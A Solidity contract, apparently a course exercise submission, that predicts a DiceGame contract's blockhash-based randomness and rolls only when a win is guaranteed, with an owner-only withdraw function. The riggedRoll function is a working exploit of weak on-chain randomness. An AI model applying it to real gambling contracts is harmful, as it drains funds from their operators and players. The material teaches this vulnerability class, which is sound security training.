pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    //NOTE: Checkpoint 3 - Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        require(address(this).balance >= _amount, "Insufficient balance");
        (bool success, ) = _addr.call{ value: _amount }("");
        require(success, "Failed to send Ether");
    }

    //NOTE: Checkpoint 2 - Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public {
        require(address(this).balance >= 0.002 ether, "Not enough ETH to play");

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 diceRoll = uint256(hash) % 16;

        if (diceRoll <= 5) {
            diceGame.rollTheDice{ value: 0.002 ether }();
        } else {
            revert("Not a winning roll");
        }
    }
    //NOTE: Checkpoint 2 - Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
